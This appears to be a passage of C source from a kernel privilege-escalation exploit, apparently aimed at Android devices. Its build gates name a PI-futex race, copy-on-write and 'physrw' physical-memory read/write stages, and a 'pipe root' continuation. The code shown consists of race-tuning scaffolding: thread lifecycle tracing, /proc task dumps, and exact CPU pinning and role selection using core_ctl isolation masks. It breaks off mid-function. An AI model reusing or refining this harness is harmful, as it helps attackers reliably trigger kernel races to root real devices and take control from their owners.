#include "common.h"

#ifndef RMG_DIAG_PI_ABORT_ON_EDEADLK
#define RMG_DIAG_PI_ABORT_ON_EDEADLK 0
#endif

#ifndef RMG_DIAG_PI_STOP_BEFORE_CMP
#define RMG_DIAG_PI_STOP_BEFORE_CMP 0
#endif

#ifndef RMG_DIAG_PI_SKIP_OWNER_CHAIN_LOCK
#define RMG_DIAG_PI_SKIP_OWNER_CHAIN_LOCK 0
#endif

#ifndef RMG_DIAG_PI_STOP_AFTER_CMP
#define RMG_DIAG_PI_STOP_AFTER_CMP 0
#endif

#ifndef RMG_DIAG_PI_RELEASE_TARGET_ON_STOP
#define RMG_DIAG_PI_RELEASE_TARGET_ON_STOP 0
#endif

#ifndef RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE
#define RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE 0
#endif

#ifndef RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE_ALLOW_NICE_STEP
#define RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE_ALLOW_NICE_STEP 0
#endif

#if RMG_DIAG_PI_STOP_BEFORE_CMP && \
    (!defined(RMG_DIAG_PI_PRE_CMP_MASK_GATE) || \
     !RMG_DIAG_PI_PRE_CMP_MASK_GATE || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_READINESS_ROUTE_ATTEMPTS) || \
     RMG_DIAG_READINESS_ROUTE_ATTEMPTS != 1)
#error "stop-before-CMP requires one durable PI-probe-only route and the pre-CMP gate"
#endif

#if RMG_DIAG_PI_STOP_AFTER_CMP && \
    ((!RMG_DIAG_PI_SKIP_OWNER_CHAIN_LOCK && \
      !RMG_DIAG_PI_RELEASE_TARGET_ON_STOP) || \
     !defined(RMG_DIAG_PI_PRE_CMP_MASK_GATE) || \
     !RMG_DIAG_PI_PRE_CMP_MASK_GATE || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_PI_FUTEX_CALL_TRACE) || \
     !RMG_DIAG_PI_FUTEX_CALL_TRACE || \
     !defined(RMG_DIAG_READINESS_ROUTE_ATTEMPTS) || \
     RMG_DIAG_READINESS_ROUTE_ATTEMPTS != 1)
#error "stop-after-CMP requires a guarded one-route durable PI-probe build with a bounded owner path"
#endif

#if RMG_DIAG_PI_RELEASE_TARGET_ON_STOP && \
    (!RMG_DIAG_PI_STOP_AFTER_CMP || RMG_DIAG_PI_SKIP_OWNER_CHAIN_LOCK || \
     RMG_DIAG_PI_ABORT_ON_EDEADLK || \
     RMG_DIAG_PI_STOP_BEFORE_CMP || \
     !defined(RMG_DIAG_STRICT_ROLE_PLACEMENT) || \
     RMG_DIAG_STRICT_ROLE_PLACEMENT || \
     !defined(RMG_DIAG_PI_OWNER_NICE1) || RMG_DIAG_PI_OWNER_NICE1 || \
     !defined(RMG_DIAG_PI_OWNER_NICE1_AFTER_CMP) || \
     RMG_DIAG_PI_OWNER_NICE1_AFTER_CMP || \
     !defined(RMG_DIAG_CFI_ONLY) || RMG_DIAG_CFI_ONLY || \
     !defined(RMG_DIAG_CFI_PHYSRW_PROOF_ONLY) || \
     RMG_DIAG_CFI_PHYSRW_PROOF_ONLY || \
     !defined(RMG_DIAG_PIPE_AFTER_CFI) || RMG_DIAG_PIPE_AFTER_CFI || \
     !defined(RMG_DIAG_PIPE_AFTER_CFI_CONTINUE) || \
     RMG_DIAG_PIPE_AFTER_CFI_CONTINUE || \
     !defined(RMG_DIAG_PIPE_PHYSRW_ONLY) || RMG_DIAG_PIPE_PHYSRW_ONLY || \
     !defined(RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL) || \
     RMG_DIAG_PIPE_ROOT_CONTINUE_EXPERIMENTAL || \
     !defined(RMG_DIAG_PI_PRE_CMP_MASK_GATE) || \
     !RMG_DIAG_PI_PRE_CMP_MASK_GATE || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_PI_FUTEX_CALL_TRACE) || \
     !RMG_DIAG_PI_FUTEX_CALL_TRACE || \
     !defined(RMG_DIAG_READINESS_ROUTE_ATTEMPTS) || \
     RMG_DIAG_READINESS_ROUTE_ATTEMPTS != 1)
#error "target-release control requires one durable, no-nice PI-probe stop build"
#endif

#if RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE && \
    (!RMG_DIAG_PI_STOP_AFTER_CMP || \
     !RMG_DIAG_PI_RELEASE_TARGET_ON_STOP || \
     !defined(RMG_DIAG_PI_PRE_CMP_MASK_GATE) || \
     !RMG_DIAG_PI_PRE_CMP_MASK_GATE || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_PI_FUTEX_CALL_TRACE) || \
     !RMG_DIAG_PI_FUTEX_CALL_TRACE || \
     !defined(RMG_DIAG_READINESS_ROUTE_ATTEMPTS) || \
     RMG_DIAG_READINESS_ROUTE_ATTEMPTS != 1 || \
     (defined(RMG_DIAG_UCLAMP_NICE_STEP) && \
      RMG_DIAG_UCLAMP_NICE_STEP && \
      !RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE_ALLOW_NICE_STEP))
#error "post-cleanup scheduler probe requires one durable stop-after-CMP route; nice step needs explicit opt-in"
#endif

#if RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE_ALLOW_NICE_STEP && \
    (!RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE || \
     !defined(RMG_DIAG_UCLAMP_NICE_STEP) || \
     !RMG_DIAG_UCLAMP_NICE_STEP || \
     !defined(RMG_DIAG_PI_OWNER_NICE1) || RMG_DIAG_PI_OWNER_NICE1 || \
     !defined(RMG_DIAG_PI_OWNER_NICE1_AFTER_CMP) || \
     RMG_DIAG_PI_OWNER_NICE1_AFTER_CMP)
#error "nice-step opt-in requires the post-cleanup probe and disabled owner nice changes"
#endif

#if RMG_DIAG_PI_SKIP_OWNER_CHAIN_LOCK && \
    ((!RMG_DIAG_PI_STOP_BEFORE_CMP && !RMG_DIAG_PI_STOP_AFTER_CMP) || \
     !defined(RMG_DIAG_PI_PRE_CMP_MASK_GATE) || \
     !RMG_DIAG_PI_PRE_CMP_MASK_GATE || \
     !defined(RMG_DIAG_PI_PROBE_ONLY) || !RMG_DIAG_PI_PROBE_ONLY || \
     !defined(RMG_DIAG_UCLAMP_TRIGGER_ONLY) || \
     !RMG_DIAG_UCLAMP_TRIGGER_ONLY || \
     !defined(RMG_DIAG_DURABLE_LOG) || !RMG_DIAG_DURABLE_LOG || \
     !defined(RMG_DIAG_PI_FUTEX_CALL_TRACE) || \
     !RMG_DIAG_PI_FUTEX_CALL_TRACE || \
     !defined(RMG_DIAG_READINESS_ROUTE_ATTEMPTS) || \
     RMG_DIAG_READINESS_ROUTE_ATTEMPTS != 1)
#error "skip-owner-chain requires a one-route durable PI-probe stop build"
#endif

#if defined(RMG_DIAG_COW_NO_SCHED_SETATTR) && \
    RMG_DIAG_COW_NO_SCHED_SETATTR
#if !defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY
#error "skipping all sched_setattr calls is restricted to COW-only diagnostics"
#endif
#endif

#if defined(RMG_DIAG_COW_STOP_BEFORE_PHYSRW) && \
    RMG_DIAG_COW_STOP_BEFORE_PHYSRW
#if !defined(RMG_DIAG_COW_ONLY) || !RMG_DIAG_COW_ONLY || \
    !defined(RMG_DIAG_COW_HELPER_WCHAN_TRACE) || \
    !RMG_DIAG_COW_HELPER_WCHAN_TRACE || \
    !defined(RMG_DIAG_COW_NO_SCHED_SETATTR) || \
    !RMG_DIAG_COW_NO_SCHED_SETATTR
#error "post-COW stop is restricted to no-sched COW helper-wchan diagnostics"
#endif
#endif

uint32_t f_wait;
uint32_t f_pi_target;
uint32_t f_pi_chain;
uint32_t f_pi_sanitize;
atomic_int route_waiter_core;
atomic_int route_waiter_pin_ready;
atomic_int route_waiter_pin_errno;
atomic_int route_consumer_pin_ready;
atomic_int route_consumer_pin_errno;
static atomic_int route_consumer_tid;
static atomic_int route_consumer_requested_cpu = ATOMIC_VAR_INIT(-1);
static atomic_int route_consumer_selected_cpu = ATOMIC_VAR_INIT(-1);
static atomic_int route_consumer_current_cpu = ATOMIC_VAR_INIT(-1);
static atomic_ullong route_consumer_affinity_mask = ATOMIC_VAR_INIT(0);
#if RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES || RMG_DIAG_COW_DYNAMIC_CONSUMER_ROLE
atomic_int route_consumer_role_cpu = ATOMIC_VAR_INIT(-1);
#endif
int rmg_diag_route_consumer_tid(void) {
  return atomic_load_explicit(&route_consumer_tid, memory_order_acquire);
}
atomic_int route_placement_error;
atomic_int waiter_ready;
atomic_int waiter_waiting;
atomic_int sanitize_ready;
atomic_int owner_started;
atomic_int owner_chain_done;
#if RMG_DIAG_PI_RELEASE_TARGET_ON_STOP
static atomic_int rmg_diag_pi_target_lock_acquired;
static atomic_int rmg_diag_pi_target_release_needed;
static atomic_int rmg_diag_pi_release_decision_ready;
#endif
#if RMG_DIAG_PI_POST_CLEANUP_SCHED_PROBE
/* 0=pending, 1=PI cleanup complete and probe may run, 2=probe ineligible. */
static atomic_int rmg_diag_pi_post_cleanup_probe_state;
static atomic_int rmg_diag_pi_post_cleanup_probe_release;
#endif
#if RMG_DIAG_PI_OWNER_NICE1
static atomic_int rmg_diag_pi_owner_nice_ready;
#endif
#if RMG_DIAG_PI_ABORT_ON_EDEADLK
atomic_int route_pi_cycle_abort;
#endif
atomic_int pi_owner_tid;
atomic_int route_done;
atomic_int waiter_tid;
atomic_int waiter_futex_returned;
atomic_int punch_consume_go;
atomic_int punch_consume_stop;
atomic_int consumer_calls;
atomic_int consumer_success;
atomic_int consumer_walk_us;
atomic_int main_route_delay_usec;
atomic_int pipe_prepare_request;
atomic_int pipe_prepare_done;
atomic_int consumer_nice_val;
#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
static atomic_llong rmg_diag_pi_lifecycle_handler_enter_us = ATOMIC_VAR_INIT(0);
static atomic_llong rmg_diag_pi_lifecycle_handler_exit_us = ATOMIC_VAR_INIT(0);
#endif
int memfd_leak;

#if RMG_DIAG_DYNAMIC_BIG_ROLES
int rmg_diag_pi_dynamic_helper_cpu = -1;
int rmg_diag_pi_dynamic_consumer_cpu = -1;
#endif
#if RMG_DIAG_PI_STRICT_DYNAMIC_ROLE_PREFLIGHT
atomic_int rmg_diag_pi_selected_strict_waiter_cpu = ATOMIC_VAR_INIT(-1);
#endif
#if RMG_DIAG_PI_DYNAMIC_ROUTE_HELPER
int rmg_diag_pi_selected_passive_helper_cpu = -1;
#endif

#ifndef RMG_DIAG_WAITER_CORE
#define RMG_DIAG_WAITER_CORE (-1)
#endif
#ifndef RMG_DIAG_CONSUMER_CORE
#define RMG_DIAG_CONSUMER_CORE CONSUMER_CORE
#endif

#if RMG_DIAG_PI_THREAD_LIFECYCLE_TRACE
static long long rmg_diag_pi_lifecycle_now_us(void) {
  struct timespec ts;
  if (clock_gettime(CLOCK_MONOTONIC, &ts) != 0)
    return -1;
  return (long long)ts.tv_sec * 1000000LL + ts.tv_nsec / 1000LL;
}

static void rmg_diag_pi_lifecycle_event(const char *event, int tid,
                                        long long related_us, long result,
                                        int result_errno) {
  long long now_us = rmg_diag_pi_lifecycle_now_us();
  long long delta_us = related_us > 0 && now_us >= related_us
                           ? now_us - related_us : -1;
  int saved_errno = errno;
  errno = 0;
  int cpu = sched_getcpu();
  int cpu_errno = cpu >= 0 ? 0 : errno;
  errno = saved_errno;

  int route_done_value = atomic_load(&route_done);
  int waiter_returned_value = atomic_load(&waiter_futex_returned);
  int consumer_tid = atomic_load(&route_consumer_tid);
  int punch_go = atomic_load(&punch_consume_go);
  int punch_stop = atomic_load(&punch_consume_stop);
  int calls = atomic_load(&consumer_calls);
  int success = atomic_load(&consumer_success);
  long long handler_enter_us = atomic_load_explicit(
      &rmg_diag_pi_lifecycle_handler_enter_us, memory_order_acquire);
  long long handler_exit_us = atomic_load_explicit(
      &rmg_diag_pi_lifecycle_handler_exit_us, memory_order_acquire);

  pr_info("RMG_PI_LIFECYCLE event=%s tid=%d cpu=%d cpu_errno=%d "
          "mono_us=%lld related_us=%lld delta_us=%lld result=%ld "
          "result_errno=%d route_done=%d waiter_returned=%d "
          "handler_enter_us=%lld handler_exit_us=%lld consumer_tid=%d "
          "punch_go=%d punch_stop=%d calls=%d success=%d\n",
          event, tid, cpu, cpu_errno, now_us, related_us, delta_us, result,
          result_errno, route_done_value, waiter_returned_value,
          handler_enter_us, handler_exit_us, consumer_tid, punch_go,
          punch_stop, calls, success);

  char detail[320];
  snprintf(detail, sizeof(detail),
           "event=%s,cpu=%d,cpu_errno=%d,mono_us=%lld,related_us=%lld,"
           "delta_us=%lld,result=%ld,result_errno=%d,route_done=%d,"
           "waiter_returned=%d,handler_enter_us=%lld,handler_exit_us=%lld,"
           "consumer_tid=%d,punch_go=%d,punch_stop=%d,calls=%d,success=%d",
           event, cpu, cpu_errno, now_us, related_us, delta_us, result,
           result_errno, route_done_value, waiter_returned_value,
           handler_enter_us, handler_exit_us, consumer_tid, punch_go,
           punch_stop, calls, success);
  if (strcmp(event, "consumer-start") != 0) {
    rmg_diag_checkpoint_text("pi-thread-lifecycle",
                             (unsigned long long)now_us,
                             (unsigned long long)(unsigned int)tid, detail);
  }
}

static void rmg_diag_pi_lifecycle_dump_tasks(const char *phase) {
  pr_info("RMG_PI_LIFECYCLE_PROCESS phase=%s pid=%d ppid=%d uid=%d\n",
          phase, getpid(), getppid(), getuid());
  DIR *task_dir = opendir("/proc/self/task");
  if (!task_dir) {
    pr_info("RMG_PI_LIFECYCLE_TASKS phase=%s open_errno=%d\n", phase, errno);
    return;
  }

  struct dirent *entry;
  while ((entry = readdir(task_dir)) != NULL) {
    char *end = NULL;
    long tid = strtol(entry->d_name, &end, 10);
    if (!entry->d_name[0] || !end || *end || tid <= 0)
      continue;

    char path[96];
    char name[64] = "?";
    char state[64] = "?";
    char wchan[96] = "?";
    snprintf(path, sizeof(path), "/proc/self/task/%ld/status", tid);
    FILE *status = fopen(path, "r");
    if (status) {
      char line[256];
      while (fgets(line, sizeof(line), status)) {
        if (strncmp(line, "Name:", 5) == 0) {
          snprintf(name, sizeof(name), "%s", line + 5);
          name[strcspn(name, "\r\n\t ")] = '\0';
        } else if (strncmp(line, "State:", 6) == 0) {
          snprintf(state, sizeof(state), "%s", line + 6);
          state[strcspn(state, "\r\n\t ")] = '\0';
        }
      }
      fclose(status);
    }

    snprintf(path, sizeof(path), "/proc/self/task/%ld/wchan", tid);
    FILE *wchan_file = fopen(path, "r");
    if (wchan_file) {
      if (fgets(wchan, sizeof(wchan), wchan_file))
        wchan[strcspn(wchan, "\r\n\t ")] = '\0';
      fclose(wchan_file);
    }
    pr_info("RMG_PI_LIFECYCLE_TASK phase=%s tid=%ld name=%s state=%s "
            "wchan=%s\n", phase, tid, name, state, wchan);
    char detail[192];
    snprintf(detail, sizeof(detail), "phase=%s,name=%s,state=%s,wchan=%s",
             phase, name, state, wchan);
    rmg_diag_checkpoint_text("pi-thread-task", (unsigned long long)tid, 0,
                             detail);
  }
  closedir(task_dir);
}
#endif

#if RMG_DIAG_PI_CONTROLLER_TRACE
static void rmg_diag_pi_controller_checkpoint(const char *event,
                                               const char *phase,
                                               unsigned long long iteration,
                                               long long started_us,
                                               long result,
                                               int result_errno) {
  long long now_us = rmg_diag_pi_lifecycle_now_us();
  long long elapsed_us = started_us > 0 && now_us >= started_us
                             ? now_us - started_us : -1;
  int saved_errno = errno;
  errno = 0;
  int cpu = sched_getcpu();
  int cpu_errno = cpu >= 0 ? 0 : errno;
  errno = saved_errno;

  int sanitize = atomic_load(&sanitize_ready);
  int waiter_pin = atomic_load(&route_waiter_pin_ready);
  int consumer_pin = atomic_load(&route_consumer_pin_ready);
  int waiter_waiting_value = atomic_load(&waiter_waiting);
  int owner_started_value = atomic_load(&owner_started);
  int waiter_returned = atomic_load(&waiter_futex_returned);
  int route_done_value = atomic_load(&route_done);
  int tid = (int)syscall(SYS_gettid);
  char detail[256];
  snprintf(detail, sizeof(detail),
           "event=%s,phase=%s,cpu=%d,cpu_errno=%d,elapsed_us=%lld,"
           "iter=%llu,sanitize=%d,waiter_pin=%d,consumer_pin=%d,"
           "waiter_waiting=%d,owner_started=%d,waiter_returned=%d,"
           "route_done=%d,result=%ld,errno=%d",
           event, phase, cpu, cpu_errno, elapsed_us, iteration, sanitize,
           waiter_pin, consumer_pin, waiter_waiting_value,
           owner_started_value, waiter_returned, route_done_value, result,
           result_errno);
  pr_info("RMG_PI_CONTROLLER event=%s phase=%s tid=%d cpu=%d elapsed_us=%lld "
          "iter=%llu sanitize=%d waiter_pin=%d consumer_pin=%d "
          "waiter_waiting=%d owner_started=%d waiter_returned=%d "
          "route_done=%d result=%ld errno=%d\n",
          event, phase, tid, cpu, elapsed_us, iteration, sanitize, waiter_pin,
          consumer_pin, waiter_waiting_value, owner_started_value,
          waiter_returned, route_done_value, result, result_errno);
  rmg_diag_checkpoint_text_force("pi-controller", (unsigned long long)now_us,
                                 (unsigned long long)(unsigned int)tid,
                                 detail);
}

static void rmg_diag_pi_controller_heartbeat_if_due(
    const char *phase, unsigned long long iteration, long long started_us,
    long long *next_heartbeat_us) {
  long long now_us = rmg_diag_pi_lifecycle_now_us();
  if (now_us < 0 || !next_heartbeat_us)
    return;
  if (*next_heartbeat_us <= 0)
    *next_heartbeat_us = started_us + 1000000LL;
  if (now_us >= *next_heartbeat_us) {
    rmg_diag_pi_controller_checkpoint("heartbeat", phase, iteration,
                                      started_us, 0, 0);
    *next_heartbeat_us = now_us + 1000000LL;
  }
}
#endif

#if RMG_DIAG_PI_STRICT_PLACEMENT && \
    (RMG_DIAG_WAITER_CORE != RMG_DIAG_COW_WAITER_CPU || \
     RMG_DIAG_CONSUMER_CORE != RMG_DIAG_COW_CONSUMER_CPU)
#error "strict PI placement role CPUs must match the PI waiter/consumer CPUs"
#endif

#if RMG_DIAG_STRICT_ROLE_PLACEMENT || RMG_DIAG_PI_WAITER_PIN_EXACT
static unsigned long long rmg_diag_strict_affinity_mask64(
    const cpu_set_t *mask) {
  unsigned long long bits = 0;
  for (int cpu = 0; cpu < 64 && cpu < CPU_SETSIZE; cpu++) {
    if (CPU_ISSET(cpu, mask))
      bits |= 1ULL << cpu;
  }
  return bits;
}

static int rmg_diag_pin_exact_cpu(int core, const char *role) {
  cpu_set_t requested, effective;
  CPU_ZERO(&requested);
  CPU_ZERO(&effective);
  if (core < 0 || core >= CPU_SETSIZE) {
    errno = EINVAL;
    pr_error("RMG_COW_CPU_PIN role=%s requested=%d invalid_cpu=1\n",
             role, core);
    return 0;
  }

  CPU_SET(core, &requested);
  errno = 0;
  int pin_ret = sched_setaffinity(0, sizeof(requested), &requested);
  int pin_errno = pin_ret == 0 ? 0 : errno;
  errno = 0;
  int effective_ret = sched_getaffinity(0, sizeof(effective), &effective);
  int effective_errno = effective_ret == 0 ? 0 : errno;
  int current_cpu = sched_getcpu();
  int effective_count = 0;
  if (effective_ret == 0) {
    for (int cpu = 0; cpu < CPU_SETSIZE; cpu++)
      effective_count += CPU_ISSET(cpu, &effective) ? 1 : 0;
  }
  unsigned long long effective_bits = effective_ret == 0
      ? rmg_diag_strict_affinity_mask64(&effective) : 0;
  int verified = pin_ret == 0 && effective_ret == 0 &&
                 effective_count == 1 && CPU_ISSET(core, &effective) &&
                 current_cpu == core;
  pr_info("RMG_COW_CPU_PIN role=%s requested=%d set=%d/%d "
          "effective=%016llx/%d current=%d verified=%d\n",
          role, core, pin_ret, pin_errno, effective_bits, effective_errno,
          current_cpu, verified);
  if (!verified) {
    errno = pin_errno ? pin_errno :
            effective_errno ? effective_errno : EINVAL;
    return 0;
  }
  return 1;
}

static int rmg_diag_widen_and_pin_exact_cpu(int core, const char *role) {
  cpu_set_t all_cpus, allowed;
  memset(&all_cpus, 0xff, sizeof(all_cpus));
  CPU_ZERO(&allowed);
  errno = 0;
  int widen_ret = sched_setaffinity(0, sizeof(all_cpus), &all_cpus);
  int widen_errno = widen_ret == 0 ? 0 : errno;
  errno = 0;
  int allowed_ret = widen_ret == 0
      ? sched_getaffinity(0, sizeof(allowed), &allowed) : -1;
  int allowed_errno = allowed_ret == 0 ? 0 :
                      widen_ret != 0 ? widen_errno : errno;
  unsigned long long allowed_bits = allowed_ret == 0
      ? rmg_diag_strict_affinity_mask64(&allowed) : 0;
  int target_allowed = allowed_ret == 0 && core >= 0 &&
                       core < CPU_SETSIZE && CPU_ISSET(core, &allowed);
  pr_info("RMG_COW_CPU_WIDEN role=%s result=%d/%d allowed=%016llx/%d "
          "target=%d target_allowed=%d\n",
          role, widen_ret, widen_errno, allowed_bits, allowed_errno, core,
          target_allowed);
  if (!target_allowed) {
    errno = allowed_errno ? allowed_errno : ENODEV;
    return 0;
  }
  return rmg_diag_pin_exact_cpu(core, role);
}

#if RMG_DIAG_PI_WAITER_PIN_EXACT
static atomic_int rmg_diag_pi_exact_waiter_cpu = ATOMIC_VAR_INIT(-1);
#ifndef RMG_DIAG_PI_WAITER_FORCE_ROUTE_CPU
#define RMG_DIAG_PI_WAITER_FORCE_ROUTE_CPU (-1)
#endif

#if RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER
static int rmg_diag_pi_pre_cmp_read_core_ctl(
    unsigned long long *online_mask_out,
    unsigned long long *isolated_mask_out);
#endif

int rmg_diag_select_exact_waiter_cpu(const char *role) {
  int candidates[] = {CORE, CORE - 1, CORE - 2};
  const char *role_name = role ? role : "unspecified";
#if RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER
  int dynamic_route = !strcmp(role_name, "pre-cmp-route-boundary") ||
                      !strcmp(role_name, "readiness-retry");
  unsigned long long dynamic_available_mask = 0;
  int dynamic_core_ctl_errno = 0;
  if (dynamic_route) {
#if RMG_DIAG_PI_DYNAMIC_ROUTE_HELPER
    __atomic_store_n(&rmg_diag_pi_selected_passive_helper_cpu, -1,
                     __ATOMIC_RELEASE);
#endif
#if RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES
    atomic_store_explicit(&route_consumer_role_cpu, -1,
                          memory_order_release);
#endif
    /* Prefer a distinct waiter CPU while leaving the configured passive
     * helper core available. The fresh core_ctl snapshot below filters out
     * isolated or offline candidates before affinity pinning. */
    candidates[0] = CORE - 1;
    candidates[1] = CORE - 2;
    candidates[2] = CORE;
#if defined(RMG_DIAG_PASSIVE_COW_HELPER_CORE) && \
    RMG_DIAG_PASSIVE_COW_HELPER_CORE >= 0
    for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
      if (candidates[i] == RMG_DIAG_PASSIVE_COW_HELPER_CORE)
        candidates[i] = -1;
    }
#endif
    unsigned long long online_mask = 0;
    unsigned long long isolated_mask = 0;
    dynamic_core_ctl_errno = rmg_diag_pi_pre_cmp_read_core_ctl(
        &online_mask, &isolated_mask);
    dynamic_available_mask = online_mask & ~isolated_mask;
    pr_info("RMG_PI_WAITER_SELECT core_ctl errno=%d online=%016llx "
            "isolated=%016llx available=%016llx helper=%d\n",
            dynamic_core_ctl_errno, online_mask, isolated_mask,
            dynamic_available_mask, RMG_DIAG_PASSIVE_COW_HELPER_CORE);
    pr_info("RMG_PI_WAITER_SELECT dynamic_route=1 prefer=%d,%d,%d "
            "helper=%d\n", candidates[0], candidates[1], candidates[2],
            RMG_DIAG_PASSIVE_COW_HELPER_CORE);
  }
#endif
  if (RMG_DIAG_PI_WAITER_FORCE_ROUTE_CPU >= 0 &&
      (!strcmp(role_name, "pre-cmp-route-boundary") ||
       !strcmp(role_name, "readiness-retry"))) {
    candidates[0] = RMG_DIAG_PI_WAITER_FORCE_ROUTE_CPU;
    candidates[1] = -1;
    candidates[2] = -1;
  }
  cpu_set_t all_cpus, allowed;
  memset(&all_cpus, 0xff, sizeof(all_cpus));
  CPU_ZERO(&allowed);

  errno = 0;
  int widen_ret = sched_setaffinity(0, sizeof(all_cpus), &all_cpus);
  int widen_errno = widen_ret == 0 ? 0 : errno;
  errno = 0;
  int allowed_ret = sched_getaffinity(0, sizeof(allowed), &allowed);
  int allowed_errno = allowed_ret == 0 ? 0 : errno;
  unsigned long long allowed_bits = allowed_ret == 0
      ? rmg_diag_strict_affinity_mask64(&allowed) : 0;
  pr_info("RMG_PI_WAITER_SELECT role=%s allowed=%016llx widen=%d/%d "
          "read=%d/%d candidates=%d,%d,%d\n",
          role_name, allowed_bits, widen_ret, widen_errno, allowed_ret,
          allowed_errno, candidates[0], candidates[1], candidates[2]);
  if (allowed_ret != 0)
    return -1;
#if !RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER
  if ((!strcmp(role_name, "pre-cmp-route-boundary") ||
       !strcmp(role_name, "readiness-retry")) && allowed_bits != 0x6fULL) {
    errno = ENODEV;
    pr_warning("RMG_PI_WAITER_SELECT role=%s affinity-mask-mismatch "
               "required=%016llx actual=%016llx; refusing to continue\n",
               role_name, 0x6fULL, allowed_bits);
    return -1;
  }
#endif

  for (size_t i = 0; i < sizeof(candidates) / sizeof(candidates[0]); i++) {
    int candidate = candidates[i];
    if (candidate < 0 || candidate >= CPU_SETSIZE ||
        !CPU_ISSET(candidate, &allowed)) {
      pr_info("RMG_PI_WAITER_SELECT candidate=%d allowed=0 selected=0\n",
              candidate);
      continue;
    }

#if RMG_DIAG_PI_DYNAMIC_ROUTE_WAITER
    if (dynamic_route) {
      int candidate_available = dynamic_core_ctl_errno == 0 &&
          candidate < 64 &&
          (dynamic_available_mask & (1ULL << candidate)) != 0;
#if RMG_DIAG_PI_DYNAMIC_ROUTE_HELPER
      static const int helper_candidates[] = {
          RMG_DIAG_PASSIVE_COW_HELPER_CORE, 6, 5, 4};
      int helper_cpu = -1;
      if (candidate_available) {
        for (size_t helper_i = 0;
             helper_i < sizeof(helper_candidates) /
                            sizeof(helper_candidates[0]);
             helper_i++) {
          int possible_helper = helper_candidates[helper_i];
          if (possible_helper < 0 || possible_helper >= 64 ||
              possible_helper >= CPU_SETSIZE ||
              possible_helper == candidate ||
              possible_helper == RMG_DIAG_COW_OBSERVER_CPU ||
              !CPU_ISSET(possible_helper, &allowed) ||
              !(dynamic_available_mask & (1ULL << possible_helper)))
            continue;
          helper_cpu = possible_helper;
          break;
        }
      }
      int helper_available = helper_cpu >= 0;
      int role_tuple_available = helper_available;
#if RMG_DIAG_PI_DYNAMIC_ROUTE_ROLES
      static const int consumer_candidates[] = {
          RMG_DIAG_CONSUMER_CORE, CORE, CORE - 1, CORE - 2,
          CORE - 3, CORE - 4, CORE - 5, CORE - 6, CORE - 7};
      int consumer_cpu = -1;
      if (candidate_available && helper_available) {
        for (size_t consumer_i = 0;
             consumer_i < sizeof(consumer_candidates) /
                              sizeof(consumer_candidates[0]);
             consumer_i++) {
          int possible_consumer = consumer_candidates[consumer_i];
          if (possible_consumer < 0 || possible_consumer >= 64 ||
              possible_consumer >= CPU_SETSIZE ||
              possible_consumer == candidate ||
              possible_consumer == helper_cpu ||
              possible_consumer == RMG_DIAG_COW_OBSERVER_CPU ||
              !CPU_ISSET(possible_consumer, &allowed) ||
              !(dynamic_available_mask & (1ULL << possible_consumer)))
            continue;
          consumer_cpu = possible_consumer;
          break;
        }
      }
      int consumer_available = consumer_cpu >= 0;
      role_tuple_available = helper_available && consumer_available;
      if (role_tuple_available) {
        __atomic_store_n(&rmg_diag_pi_selected_passive_helper_cpu,
                         helper_cpu, __ATOMIC_RELEASE);
        atomic_store_explicit(&route_consumer_role_cpu, consumer_cpu,
                              memory_order_release);
        pr_info("RMG_PI_ROUTE_ROLES selected=1 waiter=%d helper=%d "
                "consumer=%d observer=%d online_available=%016llx\n",
                candidate, helper_cpu, consumer_cpu,
                RMG_DIAG_COW_OBSERVER_CPU, dynamic_available_mask);
      } else {
        pr_info("RMG_PI_ROUTE_ROLES selected=0 waiter=%d helper=%d "
                "consumer=%d observer=%d waiter_available=%d "
                "helper_available=%d consumer_available=%d "
                "online_available=%016llx\n",
                candidate, helper_cpu, consumer_cpu,
                RMG_DIAG_COW_OBSERVER_CPU, candidate_available,
                helper_cpu >= 0, consumer_available,
                dynamic_available_mask);
      }
#else
      if (helper_available) {
        __atomic_store_n(&rmg_diag_pi_selected_passive_helper_cpu,
                         helper_cpu, __ATOMIC_RELEASE);
      }
#endif
#else
      int helper_cpu = RMG_DIAG_PASSIVE_COW_HELPER_CORE;
      int helper_available = dynamic_core_ctl_errno == 0 &&
          helper_cpu >= 0 && helper_cpu < 64 &&
          (dynamic_available_mask & (1ULL << helper_cpu)) != 0;
      int role_tuple_available = helper_available;
#endif
